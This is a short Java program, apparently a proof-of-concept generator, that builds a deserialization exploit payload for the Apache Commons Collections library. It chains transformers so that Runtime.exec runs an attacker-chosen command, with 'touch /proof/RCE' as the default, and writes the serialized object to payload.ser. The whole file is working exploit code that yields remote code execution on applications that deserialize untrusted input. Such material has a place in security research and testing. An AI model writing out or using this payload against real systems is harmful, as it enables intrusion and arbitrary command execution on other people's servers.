import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import java.io.*;
import java.lang.reflect.Field;
import java.util.*;

public class Gen {
    public static void main(String[] args) throws Exception {
        String cmd = args.length > 0 ? args[0] : "touch /proof/RCE";
        Transformer[] real = new Transformer[]{
            new ConstantTransformer(Runtime.class),
            new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]}),
            new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}),
            new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{cmd})
        };
        Transformer chain = new ChainedTransformer(new Transformer[]{ new ConstantTransformer(1) });
        Map inner = new HashMap();
        Map lazy = LazyMap.decorate(inner, chain);
        TiedMapEntry entry = new TiedMapEntry(lazy, "k");
        HashSet set = new HashSet();
        set.add(entry);
        lazy.remove("k");
        Field f = ChainedTransformer.class.getDeclaredField("iTransformers");
        f.setAccessible(true);
        f.set(chain, real);
        try (ObjectOutputStream out = new ObjectOutputStream(new FileOutputStream("payload.ser"))) {
            out.writeObject(set);
        }
        System.out.println("payload.ser written for: " + cmd);
    }
}
